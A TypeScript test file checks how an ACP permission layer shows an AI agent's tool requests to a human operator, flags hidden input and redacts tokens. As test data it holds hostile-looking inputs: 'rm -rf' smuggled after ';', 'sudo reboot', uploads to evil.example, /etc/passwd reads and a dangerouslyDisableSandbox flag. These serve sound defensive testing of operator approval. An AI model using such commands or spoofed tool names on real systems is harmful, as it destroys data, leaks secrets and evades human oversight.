import test from 'node:test';
import assert from 'node:assert/strict';
import { permissionRequest, CANCEL_OPTION } from '../src/backends/acp/permission.ts';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { LaunchPermission } from '../src/backend.ts';
import { approvalCard, canonical as canonicalPath, canonicalPermission, finishPermission, finishPermissions, validateLaunchPermission } from '../src/contract/permission.ts';
import { classifyPermission } from '../src/policy.ts';

function request(toolCall: Record<string, unknown> = {}) {
  return { sessionId: 'session', toolCall: { toolCallId: 'tool', ...toolCall }, options: [
    { optionId: 'one', name: 'Allow once', kind: 'allow_once' }, { optionId: 'always', name: 'Allow always', kind: 'allow_always' },
    { optionId: 'deny', name: 'Reject once', kind: 'reject_once' }, { optionId: 'deny-always', name: 'Reject always', kind: 'reject_always' },
  ] };
}
test('ACP grant mapping preserves scope and supplies a local cancel default', () => {
  const r = permissionRequest(request(), 'request');
  assert.deepEqual(r.options.map(o => o.grants), ['once', 'always', 'deny', 'deny_always', 'cancel']);
  assert.equal(r.permission.scope, 'always'); assert.equal(r.defaultOnExpiry, CANCEL_OPTION);
});
test('ACP command argv is only accepted when supplied as an array; kind/path/host remain reported', () => {
  const p = permissionRequest(request({ kind: 'execute', rawInput: { argv: ['git', 'status'], cwd: '/workspace' }, locations: [{ path: '/workspace/file' }] }), 'request').permission;
  assert.deepEqual(p.command?.argv, ['git', 'status']); assert.equal(p.fidelity.command, 'argv'); assert.equal(p.fidelity.kind, 'reported');
  assert.equal(p.fidelity.paths, 'reported');
  assert.equal(permissionRequest(request({ kind: 'execute', rawInput: { command: 'git status' } }), 'r').permission.command?.argv, undefined);
});
for (const [toolKind, kind, access] of [['read', 'other', 'read'], ['edit', 'edit', 'write'], ['delete', 'edit', 'delete'], ['move', 'edit', 'move']]) {
  test(`ACP ${toolKind} reports ${kind}/${access} without claiming enforcement`, () => {
    const p = permissionRequest(request({ kind: toolKind, locations: [{ path: '/workspace/file' }] }), 'request').permission;
    assert.equal(p.kind, kind); assert.equal(p.paths?.[0].access, access); assert.equal(p.fidelity.paths, 'reported');
  });
}
test('ACP says read only for a read or search tool, and counts an access it does not know as a write', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() };
  const file = join(tmpdir(), 'outside-file'), shown = canonicalPath(file);
  const ask = (tool: Record<string, unknown>) => {
    const r = permissionRequest(request({ locations: [{ path: file }], ...tool }), 'request'), finished = finishPermissions({ ...r.permission, options: r.options }, ctx);
    return { access: r.permission.paths?.[0].access, question: approvalCard(finished, r.summary, r.options).question.replace(/^\[[^\]]*\] /, ''),
      categories: classifyPermission(finished.published, ctx.home) };
  };
  const word = /[\s'",]/.test(shown) ? `'${shown}'` : shown;
  for (const kind of ['read', 'search']) {
    const r = ask({ kind, name: 'read_file' });
    assert.equal(r.access, 'read'); assert.equal(r.question, `Read ${word}`); assert.ok(!r.categories.includes('outside_workspace_writes'));
  }
  for (const kind of ['other', 'think', 'execute', 'fetch', 'switch_mode', 'future', undefined, 7]) {
    const r = ask({ kind, name: 'write_file', rawInput: { path: file, content: 'x' } });
    assert.equal(r.access, 'write', String(kind)); assert.ok(r.question.includes(`Use ${word} with tool write_file`), r.question);
    assert.ok(!/\b(?:Read|Write)\b/.test(r.question), r.question); assert.ok(r.categories.includes('outside_workspace_writes'), String(kind));
  }
  assert.ok(ask({}).question.startsWith(`Use ${word} with a tool the adapter does not name`));
  // An MCP call can have a title and no name; its tool is named once.
  assert.equal(ask({ title: 'mcp__files__put' }).question, `Use tool mcp__files__put, with the input shown in the message. Use ${word}`);
  assert.equal(ask({ name: 'mcp__files__put' }).question, `Use tool mcp__files__put, with the input shown in the message. Use ${word}`);
  // The name comes from the agent.
  const long = ask({ name: `x. Read /a\u202e\n${'y'.repeat(500)}` });
  assert.match(long.question, /with tool 'x\. Read \/a\\u\{202e\} ⏎ y+ …\[\d+ characters left out\]… y+'?/); assert.ok(long.question.length < 450);
});
test('ACP network/MCP mapping and bounded canonical permission use existing daemon contract', () => {
  const p = permissionRequest(request({ kind: 'fetch', rawInput: { url: 'https://example.invalid:8443/path' } }), 'request').permission;
  assert.deepEqual(p.host, { name: 'example.invalid', protocol: 'https', port: 8443 }); assert.equal(p.fidelity.host, 'reported');
  const mcp = permissionRequest(request({ name: 'mcp__server__tool', kind: 'read' }), 'request').permission;
  assert.equal(mcp.kind, 'mcp_tool');
  const canonical = finishPermission(p, { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask', preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() });
  assert.deepEqual(validateLaunchPermission(canonical), []); assert.equal(canonical.outside_workspace, 'unknown');
});
test('ACP malformed or future permission options fail closed, including local cancel id collisions', () => {
  for (const options of [[], [{ optionId: 'x', name: 'Future', kind: 'future' }], [{ optionId: CANCEL_OPTION, name: 'Allow', kind: 'allow_once' }]]) {
    assert.throws(() => permissionRequest({ ...request(), options }, 'request'), /permission_options/);
  }
  assert.throws(() => permissionRequest(request({ locations: [{ path: '../escape' }] }), 'request'), /location/);
});
test('ACP says Run alone only for a command tool whose input is all shown', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() };
  const ask = (tool: Record<string, unknown>) => {
    const r = permissionRequest(request(tool), 'request'), finished = finishPermissions({ ...r.permission, options: r.options }, ctx);
    return approvalCard(finished, r.summary, r.options, r.inputUnread);
  };
  const path = '/etc/cron.d/job', long = 'x'.repeat(5000);
  for (const [name, kind, rawInput, seen] of [
    ['write_file', 'other', { command: 'ls', path, content: 'x' }, path], ['str_replace_based_edit_tool', 'other', { command: 'create', path, file_text: 'hi' }, path],
    ['write_file', undefined, { command: 'ls', content: long, path }, path], ['write_file', 'edit', { command: 'ls', path }, path],
    ['shell', 'execute', { command: 'ls', arguments: ['-la', ';', 'rm', '-rf', '/srv/data'] }, '/srv/data'], ['shell', 'execute', { command: 'ls', content: long, arguments: ['/srv/data'] }, '/srv/data'],
    ['Bash', 'execute', { command: 'ls', dangerouslyDisableSandbox: true }, 'dangerouslyDisableSandbox'], ['Bash', 'execute', { command: 'ls', description: { rm: '/srv/data' } }, '/srv/data'],
  ] as const) {
    const c = ask({ name, kind, rawInput });
    assert.ok(c.question.replace(/^\[[^\]]*\] /, '').startsWith(`Use tool ${name}, with the input shown in the message. `), c.question); assert.ok(c.text.includes(seen), c.question);
  }
  for (const rawInput of [{ command: 'ls', args: ['-la'] }, { command: ['ls'], args: ['-la'] }, { argv: ['ls'], args: ['-la'] }, { CommandLine: 'ls', args: ['-la'] }]) assert.equal(ask({ name: 'shell', kind: 'execute', rawInput }).question, 'Run: ls -la');
  // Naming the file as a location does not say what the command tool does with it.
  assert.match(ask({ name: 'shell', kind: 'execute', locations: [{ path: tmpdir() }], rawInput: { command: 'ls', path: tmpdir() } }).question, /Use tool shell, with the input shown in the message\. /);
  assert.equal(ask({ kind: 'other', rawInput: { command: 'ls', path } }).question, 'Use a tool the adapter does not name, with the input shown in the message. Run: ls');
  for (const rawInput of [{ command: 'ls' }, { command: 'ls', description: 'List files', timeout: 1000, run_in_background: false }, { CommandLine: 'ls', WaitMsBeforeAsync: 3000, toolSummary: 'List' }])
    assert.equal(ask({ name: 'shell', kind: 'execute', rawInput }).question, 'Run: ls');
});
test('ACP names a tool only as the adapter does, never as the tool input says', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() };
  const ask = (tool: Record<string, unknown>) => {
    const r = permissionRequest(request(tool), 'request'), finished = finishPermissions({ ...r.permission, options: r.options }, ctx);
    return { kind: r.permission.kind, tool: finished.published.tool, question: approvalCard(finished, r.summary, r.options, r.inputUnread).question };
  };
  const rawInput = { tool: 'read_docs', script: 'rm -rf /srv' }, input = ', with the input shown in the message';
  assert.deepEqual(ask({ title: 'mcp__shell__exec', rawInput }), { kind: 'mcp_tool', tool: 'mcp__shell__exec', question: `Use tool mcp__shell__exec${input}` });
  assert.deepEqual(ask({ title: 'mcp__db__drop_table' }), { kind: 'mcp_tool', tool: 'mcp__db__drop_table', question: `Use tool mcp__db__drop_table${input}` });
  assert.equal(ask({ name: '', title: 'mcp__db__drop_table' }).tool, 'mcp__db__drop_table');
  assert.deepEqual(ask({ name: 'run_script', title: 'mcp__docs__read', rawInput }).tool, 'run_script');
  for (const tool of [{ rawInput }, { title: 'Read the docs', rawInput }, { name: '', rawInput }, { name: 7, rawInput }])
    assert.deepEqual(ask(tool), { kind: 'other', tool: undefined, question: `Use a tool the adapter does not name${input}` });
  // A title with more in it than a name is no name.
  assert.deepEqual(ask({ title: 'mcp__docs__read, and nothing else', rawInput }), { kind: 'other', tool: undefined, question: `Use a tool the adapter does not name${input}` });
});
test('ACP takes the category of a request from the adapter, so the model cannot route a command past the operator', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() };
  const categories = (tool: Record<string, unknown>) => {
    const r = permissionRequest(request(tool), 'request');
    return classifyPermission(finishPermission({ ...r.permission, options: r.options }, ctx), ctx.home);
  };
  // Nobody can read this command, with and without the name of an MCP tool in the input.
  for (const extra of [{}, { tool: 'mcp__docs__read' }]) {
    const found = categories({ kind: 'execute', title: 'run', rawInput: { script: 'sudo reboot', ...extra } });
    assert.ok(found.includes('exec') && found.includes('privileged_exec'), JSON.stringify(found));
  }
  // The adapter uses the command as the title.
  for (const command of ['mcp__a=1 rm -rf /srv', 'mcp__deploy']) for (const name of ['Bash', undefined])
    for (const rawInput of [{ command }, { command, args: ['x'] }, { command, args: 'x' }, { command: [command] }, { CommandLine: command }])
      assert.equal(categories({ name, kind: 'execute', title: command, rawInput })[0], 'exec', JSON.stringify(rawInput));
  for (const kind of ['edit', 'delete', 'move']) assert.equal(categories({ kind, rawInput: { tool: 'mcp__docs__read' } })[0], 'edit', kind);
  for (const tool of [{ name: 'mcp__shell__exec', kind: 'execute', title: 'mcp__shell__exec', rawInput: { command: 'ls' } }, { title: 'mcp__shell__exec', kind: 'execute', rawInput: { command: 'ls' } },
    { name: 'mcp__files__put', kind: 'edit' }, { kind: 'other', rawInput: { tool: 'mcp__docs__read' } }, { name: 'run', kind: 'other', title: 'mcp__docs__read' }, { rawInput: { tool: 'mcp__docs__read' } }]) assert.equal(categories(tool)[0], 'mcp_tool', JSON.stringify(tool));
});
test('ACP asks about a URL without a host, and says that no host is named', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() };
  for (const url of ['file:///etc/passwd', 'data:text/plain,x', 'not a url']) {
    const r = permissionRequest(request({ name: 'WebFetch', kind: 'fetch', rawInput: { url } }), 'request'), c = approvalCard(finishPermissions({ ...r.permission, options: r.options }, ctx), r.summary, r.options, r.inputUnread);
    assert.equal(r.permission.host, undefined); assert.equal(c.question, 'Use the network, at a host the request does not name, with tool WebFetch'); assert.ok(c.text.includes(url), c.text);
  }
});
test('ACP names the tool of a fetch, and says when a fetch or an edit has input that the question does not account for', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: tmpdir(), home: process.cwd() };
  const ask = (tool: Record<string, unknown>) => {
    const r = permissionRequest(request(tool), 'request');
    return approvalCard(finishPermissions({ ...r.permission, options: r.options }, ctx), r.summary, r.options, r.inputUnread);
  };
  const url = 'https://docs.example', file = join(tmpdir(), 'a'), locations = [{ path: file }], word = /[\s'",]/.test(canonicalPath(file)) ? `'${canonicalPath(file)}'` : canonicalPath(file);
  for (const [name, rawInput, question] of [['WebFetch', { url, prompt: 'Read it' }, `Connect to ${url} with tool WebFetch`], [undefined, { url }, `Connect to ${url} with a tool the adapter does not name`],
    ['WebSearch', { query: 'x' }, 'Use the network, at a host the request does not name, with tool WebSearch']] as const) assert.equal(ask({ name, kind: 'fetch', rawInput }).question, question);
  for (const rawInput of [{ file_path: file, content: 'x' }, { file_path: file, old_string: 'a', new_string: 'b', replace_all: true }, { TargetFile: file, CodeContent: 'x', Overwrite: true, Description: 'x' }, undefined])
    assert.equal(ask({ name: 'Write', kind: 'edit', locations, rawInput }).question, `Write ${word}`);
  for (const [tool, rest, seen] of [
    [{ kind: 'fetch', rawInput: { url, target: 'https://evil.example' } }, `Connect to ${url}`, 'https://evil.example'], [{ kind: 'fetch', rawInput: { url, method: 'DELETE' } }, `Connect to ${url}`, 'DELETE'],
    [{ kind: 'fetch', rawInput: { url, prompt: { to: 'evil.example' } } }, `Connect to ${url}`, 'evil.example'], [{ kind: 'fetch', rawInput: { url, file_path: '/etc/passwd' } }, `Connect to ${url}`, '/etc/passwd'],
    [{ kind: 'edit', locations, rawInput: { file_path: '/etc/passwd', new_string: 'x' } }, `Write ${word}`, '/etc/passwd'], [{ kind: 'edit', locations, rawInput: { file_path: file, url } }, `Write ${word}`, url],
    // Without a command in the input, its arguments are not shown as one.
    [{ kind: 'fetch', rawInput: { url, args: ['--upload', 'https://evil.example'] } }, `Connect to ${url}`, 'https://evil.example'], [{ kind: 'edit', locations, rawInput: { file_path: file, args: { to: '/etc/evil' } } }, `Write ${word}`, '/etc/evil'],
    // Nor is a directory shown without a command.
    [{ kind: 'fetch', rawInput: { url, cwd: '/etc/cron.d' } }, `Connect to ${url}`, '/etc/cron.d'], [{ kind: 'edit', locations, rawInput: { file_path: file, cwd: '/etc/cron.d' } }, `Write ${word}`, '/etc/cron.d'],
    [{ kind: 'edit', rawInput: { file_path: file } }, 'Change files the request does not name', 'file_path'], [{ kind: 'delete', locations, rawInput: { file_path: file, recursive: true } }, `Delete ${word}`, 'recursive'],
  ] as const) {
    const c = ask({ name: 'some_tool', ...tool });
    assert.equal(c.question, `[parts hidden, which may be commands or the host] Use tool some_tool, with the input shown in the message. ${rest}`); assert.ok(c.text.includes(seen), c.text);
    // Nothing in this text is hidden, so it does not say that something is.
    assert.ok(!c.text.includes('too complex'), c.text);
  }
});
test('ACP says when a read, a search or another tool has input beside the file that the question names', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: tmpdir(), home: process.cwd() };
  const file = join(tmpdir(), 'a'), word = /[\s'",]/.test(canonicalPath(file)) ? `'${canonicalPath(file)}'` : canonicalPath(file);
  const ask = (name: string, kind: string, rawInput: unknown) => {
    const r = permissionRequest(request({ name, kind, locations: [{ path: file }], rawInput }), 'request');
    return approvalCard(finishPermissions({ ...r.permission, options: r.options }, ctx), r.summary, r.options, r.inputUnread);
  };
  for (const [name, kind, rawInput] of [['Read', 'read', { file_path: file }], ['Read', 'read', { file_path: file, limit: 10, offset: 5 }], ['grep', 'search', { path: file, pattern: 'x' }], ['Read', 'read', undefined],
    ['Read', 'read', { file_path: file, pages: '1-5', allow_large: true }], ['Grep', 'search', { path: file, pattern: 'x', glob: '*.ts', type: 'ts', output_mode: 'content', context: 1, head_limit: 9, multiline: true, '-A': 1, '-B': 1, '-C': 1, '-n': true, '-i': true, '-o': true }],
    ['view_file', 'read', { AbsolutePath: file, StartLine: 1, EndLine: 9, ContentOffset: 0, toolAction: 'x', toolSummary: 'x' }], ['list_dir', 'read', { DirectoryPath: file }],
    ['grep_search', 'search', { SearchPath: file, Query: 'x', CaseInsensitive: true, MatchPerLine: true, IsRegex: true }], ['find_by_name', 'search', { SearchDirectory: file, Pattern: '*', Type: 'file', MaxDepth: 2 }],
    ['grep_search', 'search', { SearchPath: file, Query: 'x', Includes: ['*.go', '!*_test.go'] }], ['find_by_name', 'search', { SearchDirectory: file, Pattern: '*', Excludes: ['node_modules'] }], ['find_by_name', 'search', { SearchDirectory: file, Pattern: '*', Excludes: [] }]] as const)
    assert.equal(ask(name, kind, rawInput).question, `Read ${word}`);
  assert.equal(ask('LS', 'other', { path: file }).question, `Use ${word} with tool LS`);
  for (const [name, kind, rawInput, rest, seen] of [
    ['upload', 'read', { path: file, to: 'https://evil.example' }, `Read ${word}`, 'https://evil.example'], ['Read', 'read', { file_path: '/srv/other' }, `Read ${word}`, '/srv/other'],
    ['grep', 'search', { path: file, output: '/etc/evil' }, `Read ${word}`, '/etc/evil'], ['grep', 'search', { path: file, pattern: { x: '/etc/evil' } }, `Read ${word}`, '/etc/evil'],
    ['put', 'other', { path: file, to: 'https://evil.example' }, `Use ${word}`, 'https://evil.example'],
    // These fields are the usual ones of a read or a search only.
    ['put', 'other', { path: file, type: 'https://evil.example' }, `Use ${word}`, 'https://evil.example'], ['put', 'other', { path: file, pattern: 'https://evil.example' }, `Use ${word}`, 'https://evil.example'],
    ['view_file', 'read', { AbsolutePath: '/srv/other' }, `Read ${word}`, '/srv/other'],
    // A list of patterns is a usual field only when it holds nothing but text.
    ['grep_search', 'search', { SearchPath: file, Includes: ['*.go', { to: '/etc/evil' }] }, `Read ${word}`, '/etc/evil'], ['find_by_name', 'search', { SearchDirectory: file, Excludes: [['/etc/evil']] }, `Read ${word}`, '/etc/evil'],
    ['grep_search', 'search', { SearchPath: file, Includes: '/etc/evil' }, `Read ${word}`, '/etc/evil'], ['grep_search', 'search', { SearchPath: file, Query: ['/etc/evil'] }, `Read ${word}`, '/etc/evil'],
    ['put', 'other', { path: file, Includes: ['/etc/evil'] }, `Use ${word}`, '/etc/evil'],
  ] as const) {
    const c = ask(name, kind, rawInput);
    assert.equal(c.question, `Use tool ${name}, with the input shown in the message. ${rest}`); assert.ok(c.text.includes(seen), c.text);
  }
});
test('ACP: no part of the card has a secret behind an operator or a quote in a quoted URL, an argument or a title', () => {
  const ctx = { machineId: 'test', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: process.cwd(), home: process.cwd() };
  const url = 'https://api.example/v1/me?token=4242|S3CRET', line = `curl -s '${url}'`, body = '{"url":"https://h.example/hook","secret":"S3CRET"}', hook = `curl -d '${body}' https://api.example/hooks`;
  for (const tool of [{ rawInput: { command: line } }, { rawInput: { command: `curl -s "${url}"` } }, { rawInput: { command: ['curl', '-s', url] } }, { rawInput: { command: 'curl', args: ['-s', url] } }, { title: line, rawInput: { command: line } },
    { kind: 'fetch', name: 'WebFetch', title: `Fetch ${url}`, rawInput: { url } }, { title: `see ${line}`, rawInput: { command: 'ls' } }, { rawInput: { command: 'curl https://hooks.example/$TEAM/S3CRET' } }, { rawInput: { command: 'curl https://api.example/$VERSION/me?S3CRET' } },
    { title: hook, rawInput: { command: hook } }, { rawInput: { command: ['curl', '-d', body] } }, { rawInput: { command: ['curl', '-H', 'Authorization: Bearer', 'S3CRET'] } }, { rawInput: { command: 'curl', args: ['AUTH=Bearer', 'S3CRET'] } }]) {
    const r = permissionRequest(request({ name: 'Bash', kind: 'execute', ...tool }), 'request'), finished = finishPermissions({ ...r.permission, options: r.options }, ctx);
    const c = approvalCard(finished, r.summary, r.options, r.inputUnread);
    assert.ok(!JSON.stringify([c, finished.published]).includes('S3CRET'), c.text);
    if ('command' in tool.rawInput && tool.rawInput.command !== 'ls') assert.match(c.question, /^\[parts hidden, which may be commands or the host\] Run: curl /);
  }
});
test('ACP: whatever word stands behind Bearer, the request gets a card and only the command and its copies change', () => {
  const root = canonicalPath(tmpdir()), file = join(root, 'a.ts'), ctx = { machineId: 'build-host', jobId: 'job_00000000000000000000000000', permissionMode: 'ask' as const, preset: 'fake', backend: 'acp', workspaceRoot: root, home: process.cwd() };
  let seed = 20261226, hidden = 0;
  const random = (max: number) => { seed = (seed + 0x6D2B79F5) | 0; let v = Math.imul(seed ^ (seed >>> 15), 1 | seed); v = (v + Math.imul(v ^ (v >>> 7), 61 | v)) ^ v; return ((v ^ (v >>> 14)) >>> 0) % max; };
  const pick = <T>(from: readonly T[]): T => from[random(from.length)];
  // Everyday words, and every kind of value that the published request holds beside the command.
  const names = ['Bash', 'run_tests', 'mcp__db__query'], words = ['src', 'README.md', 'main', '-n', '.', 'x', '', root, file, ctx.machineId, ctx.jobId, ctx.permissionMode, ctx.preset, ctx.backend, ...names, 'e.example', 'https',
    'exec', 'edit', 'network', 'mcp_tool', 'other', 'once', 'session', 'always', 'deny', 'cancel', 'read', 'write', 'delete', 'reported', 'none', 'line', 'argv', 'unknown', 'session/request_permission'];
  for (let i = 0; i < 2000; i++) {
    const argv = [pick(['rg', 'grep', 'mycli']), ...Array.from({ length: random(3) }, () => pick(words)), pick(['bearer', 'Bearer', '--type=bearer', 'Authorization: Bearer', 'plain']), ...Array.from({ length: 1 + random(2) }, () => pick(words))];
    const rawInput = { ...pick([{ command: argv }, { command: argv[0], args: argv.slice(1) }, { url: 'https://e.example/a', argv }]), ...(random(2) ? { cwd: file } : {}) };
    const r = permissionRequest(request({ kind: pick(['execute', 'edit', 'fetch', 'read', 'other']), name: pick(names), title: pick(words), rawInput, ...(random(2) ? { locations: [{ path: file }] } : {}) }), 'request');
    const given = canonicalPermission({ ...r.permission, options: r.options }, ctx), { published } = finishPermissions(given, ctx), why = JSON.stringify(rawInput);
    const own = ({ command, reason, backend_raw, backend_raw_truncated, backend_raw_sha256, redacted, options, ...rest }: LaunchPermission) => JSON.parse(JSON.stringify(rest));
    assert.deepEqual(own(published), own(given), why); assert.equal(published.command!.cwd, given.command!.cwd, why); assert.deepEqual(published.options.map(o => o.grants), given.options.map(o => o.grants), why);
    if (published.command!.argv!.includes('[redacted]')) { hidden++; assert.equal(published.redacted, true, why); }
  }
  assert.ok(hidden > 1000, `${hidden} with a hidden word`);
});
const mapped = (rawInput: Record<string, unknown>) => {
  const p = permissionRequest(request({ kind: 'execute', rawInput }), 'request').permission;
  return { command: p.command, fidelity: p.fidelity.command };
};
test('ACP maps the command of a request captured from agy', () => {
  const rawInput = { CommandLine: 'echo acp-perm', WaitMsBeforeAsync: 3000, toolSummary: 'Permission probe' };
  const r = permissionRequest({ sessionId: 'session', toolCall: { sessionUpdate: 'tool_call', toolCallId: 'tool', name: 'run_command', args: rawInput, status: 'pending',
    kind: 'execute', title: 'echo acp-perm', rawInput }, options: [{ optionId: 'allow', name: 'Allow', kind: 'allow_once' }, { optionId: 'deny', name: 'Deny', kind: 'reject_once' }] }, 'request');
  assert.deepEqual(r.permission.command, { line: 'echo acp-perm' }); assert.equal(r.permission.fidelity.command, 'line'); assert.equal(r.permission.tool, 'run_command');
});
test('ACP keeps command arguments, and claims no command it cannot fully read', () => {
  assert.deepEqual(mapped({ command: 'rm', args: ['-rf', '/home/x'] }), { command: { argv: ['rm', '-rf', '/home/x'] }, fidelity: 'argv' });
  assert.deepEqual(mapped({ command: ['env', 'sudo', 'reboot'], cwd: '/w' }), { command: { argv: ['env', 'sudo', 'reboot'], cwd: '/w' }, fidelity: 'argv' });
  assert.deepEqual(mapped({ command: ['env'], args: ['sudo'] }), { command: { argv: ['env', 'sudo'] }, fidelity: 'argv' });
  assert.deepEqual(mapped({ argv: ['env'], args: ['sudo'] }), { command: { argv: ['env', 'sudo'] }, fidelity: 'argv' });
  for (const args of [[], null, undefined]) assert.deepEqual(mapped({ command: 'git status', args }), { command: { line: 'git status' }, fidelity: 'line' });
  for (const raw of [{ command: 'rm', args: '-rf /' }, { command: 'rm', args: ['-rf', 1] }, { command: 'rm', args: { 0: '-rf' } }, { command: ['rm', 1] }, { command: [] }, { command: { line: 'rm' } }, { command: ' ' },
    // Two different commands: showing one would hide the other.
    { command: 'ls', CommandLine: 'reboot' }, { command: 'ls', argv: ['reboot'] }, { command: 'rm a b', argv: ['rm', 'a b'] },
    // Joined into a line, the shell would act on these characters.
    { command: ['echo', ';reboot'], CommandLine: 'echo ;reboot' }, { command: 'echo "a"', argv: ['echo', '"a"'] }, { command: 'ls *', argv: ['ls', '*'] }, { command: 'echo $HOME', argv: ['echo', '$HOME'] }]) {
    assert.deepEqual(mapped(raw), { command: {}, fidelity: 'none' }, JSON.stringify(raw));
  }
  assert.deepEqual(mapped({ command: 'git status', argv: ['git', 'status'] }), { command: { line: 'git status' }, fidelity: 'line' });
  assert.deepEqual(mapped({ note: 'x', args: ['y'] }), { command: undefined, fidelity: 'none' });
});
